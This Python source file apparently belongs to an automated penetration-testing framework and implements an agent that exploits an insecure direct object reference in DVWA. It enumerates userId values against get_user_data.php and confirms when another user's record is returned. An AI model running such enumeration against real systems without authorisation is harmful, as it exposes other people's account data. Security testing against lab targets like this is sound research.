"""Access Control IDOR agent with real HTTP execution."""

from __future__ import annotations

from foundation.discovery import open_method_session, close_method_session, method_probe_reuse

import logging
import json
import re
from typing import Any

from agents.agent_telemetry import exploit_event, probe_event
from foundation.http_client import http_accounted
from agents.state_utils import agent_visit_gate, candidate_payloads_for_stage, make_update, merge_probe_observations, normalize_security_level, previously_executed_exploit_payloads, visit_block_update
from core.state import ExploitationState, MODULE_TO_KG_NODE
from foundation.session_manager import DVWASession, session_fingerprint
from foundation.verifier import Verifier
from agents.access_control.session import permission_evidence_fields, user_object_id

logger = logging.getLogger(__name__)

AGENT_ID = "ac_idor"
MODULE_PATH = "/vulnerabilities/authbypass/get_user_data.php"
_PROBE_OBSERVATION_KEY = "object_ids_enumerable"

# Signals indicating the response contains user-specific data
_DATA_SIGNALS = [
    "admin", "gordonb", "pablo", "smithy",
    "first name", "surname", "user id",
    "password",
]


def _contains_target_record(body: str, user_id: str) -> bool:
    """Require the requested user record, rather than generic page visibility."""
    try:
        decoded = json.loads(body)
    except (TypeError, ValueError):
        decoded = None
    rows = decoded if isinstance(decoded, list) else [decoded] if isinstance(decoded, dict) else []
    for row in rows:
        if not isinstance(row, dict):
            continue
        identifier = next((str(row[key]) for key in ("user_id", "userId", "id") if row.get(key) is not None), None)
        text = " ".join(str(value) for value in row.values()).lower()
        if identifier == str(user_id) and (user_id != "1" or "admin" in text):
            return True
    # Some DVWA fixture variants return the row in HTML rather than JSON.
    if user_id == "1" and re.search(r"(?:user\s*id|user_id|id)\s*[:=\" ]+1\b.{0,160}\badmin\b|\badmin\b.{0,160}(?:user\s*id|user_id|id)\s*[:=\" ]+1\b", body, re.I | re.S):
        return True
    return False


@http_accounted(role="detection_control", method=AGENT_ID)
def _probe_preconditions(
    session: DVWASession, payloads: list[str], already_tried: set[str]
) -> tuple[bool, list[str], dict[str, bool], list[dict]]:
    """Enumerate predictable object IDs to detect IDOR.

    Returns (precondition_met, tried_payloads, observations, telemetry_events).
    """
    observations: dict[str, bool] = {}
    tried: list[str] = []
    events: list[dict] = []
    verifier = Verifier()
    pre_control_fingerprint = session_fingerprint(session)

    sent_any = False
    responses: list[tuple[str, str, int]] = []  # (payload, text, length)
    for payload in payloads:
        if payload in already_tried:
            continue
        candidate_id = getattr(payload, "candidate_id", None)
        sent_any = True
        try:
            test_id = payload.strip()
            if test_id == "1":
                continue
            tried.append(payload)
            resp = session.get(MODULE_PATH, params={"userId": test_id})
            events.append(probe_event(AGENT_ID, f"userId={test_id}", resp.status_code, False,
                endpoint=MODULE_PATH, response=resp,
                control_id=getattr(payload, "control_id", None)))
            events[-1]["payload"].update(permission_evidence_fields(session, session._principal_id,
                session._initial_session_fingerprint, object_id=user_object_id(test_id)))
            events[-1]["payload"]["pre_control_session_fingerprint"] = pre_control_fingerprint
            if resp.status_code == 200:
                responses.append((test_id, resp.text, len(resp.text)))
                records_visible = bool(_parse_records(resp.text))
                if records_visible or verifier.contains_any(resp.text, _DATA_SIGNALS).ok:
                    events[-1]["payload"].update(signal_detected=True, verification_status="prerequisite_signal",
                        verification_reason="verified_probe_precondition")
                    observations[_PROBE_OBSERVATION_KEY] = True
                    return True, tried, observations, events
        except Exception as exc:
            logger.warning("[%s] PROBE request failed: %s", AGENT_ID, exc)
            events.append(probe_event(AGENT_ID, f"userId={payload}", None, False,
                control_id=getattr(payload, "control_id", None)))

    if not sent_any:
        return False, tried, {}, events
    observations[_PROBE_OBSERVATION_KEY] = False
    return False, tried, observations, events


@http_accounted(phase="method", role="candidate", method=AGENT_ID)
def _attempt_exploit(
    session: DVWASession, payloads: list[str], already_tried: set[str]
) -> tuple[list[str], list[str], list[dict]]:
    """Confirm unauthorized data access. Returns (tried, confirmed_vulns, events)."""
    tried: list[str] = []
    events: list[dict] = []
    confirmed: list[str] = []

    verifier = Verifier()

    for payload in payloads:
        if payload in already_tried:
            continue
        candidate_id = getattr(payload, "candidate_id", None)
        tried.append(payload)
        try:
            test_id = payload.strip()
            resp = session.get(MODULE_PATH, params={"userId": test_id})
            visible = resp.status_code == 200 and _contains_target_record(resp.text, test_id)
            events.append(exploit_event(AGENT_ID, f"userId={test_id}", resp.status_code, visible,
                endpoint=MODULE_PATH, response=resp, candidate_id=candidate_id))
            events[-1]["payload"].update(permission_evidence_fields(session, session._principal_id,
                session._initial_session_fingerprint, object_id=user_object_id(test_id),
                consumed_source_evidence_id=getattr(session, "_consumed_source_evidence_id", None)))
            if visible:
                events[-1]["payload"].update(signal_detected=True, verification_status="confirmed",
                    verification_reason="verified_permission_candidate")

                confirmed.append(MODULE_TO_KG_NODE[AGENT_ID])
                break
        except Exception as exc:
            logger.warning("[%s] EXPLOIT request failed: %s", AGENT_ID, exc)
            events.append(exploit_event(AGENT_ID, f"userId={payload}", None, False,
                candidate_id=candidate_id))

    return tried, confirmed, events

def ac_idor_agent(state: ExploitationState) -> dict[str, Any]:
    """Execute validated candidates in the measured session and retain verifier evidence."""
    target_url = state.get("target_url", "")
    security_level = normalize_security_level(state.get("security_level"))

    if not target_url:
        return make_update(state=state, module_name=AGENT_ID, tried_payloads=[])
    visit_gate = agent_visit_gate(state, AGENT_ID)
    if not visit_gate["allow"]:
        return visit_block_update(state, AGENT_ID, stop=visit_gate["stop"], gate=visit_gate["gate"])

    session = None
    try:
        session = open_method_session(state, AGENT_ID)

        confirmed_vulns: list[str] = []
        achieved_outcomes: list[str] = []

        telemetry_events: list[dict[str, Any]] = []
        all_tried: list[str] = []
        observations: dict[str, bool] = {}

        probe_update, reuse_events = method_probe_reuse(state, AGENT_ID)
        telemetry_events.extend(reuse_events)

        all_exploit = candidate_payloads_for_stage(state, AGENT_ID, security_level, "exploit")
        exploit_done = previously_executed_exploit_payloads(
            state, AGENT_ID, state.get("selected_visit_id"))

        tried, confirmed, exploit_events = _attempt_exploit(
            session, all_exploit, exploit_done
        )
        all_tried.extend(tried)
        telemetry_events.extend(exploit_events)

        confirmed_vulns.extend(confirmed)


        update = make_update(
            state=state, module_name=AGENT_ID,
            tried_payloads=all_tried,
            confirmed_vulns=confirmed_vulns or None,
            achieved_outcomes=achieved_outcomes or None,
            telemetry_events=telemetry_events,
        )
        merge_probe_observations(update, probe_update, state, observations)
        return update
    except Exception as exc:
        logger.warning("[%s] Session or execution failed: %s", AGENT_ID, exc)
        return make_update(
            state=state, module_name=AGENT_ID, tried_payloads=[],
            failure_agents=[AGENT_ID],
            execution_error=exc,
        )
    finally:
        if session is not None:
            close_method_session(state, AGENT_ID, session)


def _parse_records(body: str) -> list[dict]:
    try:
        rows = json.loads(body)
    except (TypeError, ValueError):
        return []
    return [row for row in rows if isinstance(row, dict)] if isinstance(rows, list) else []
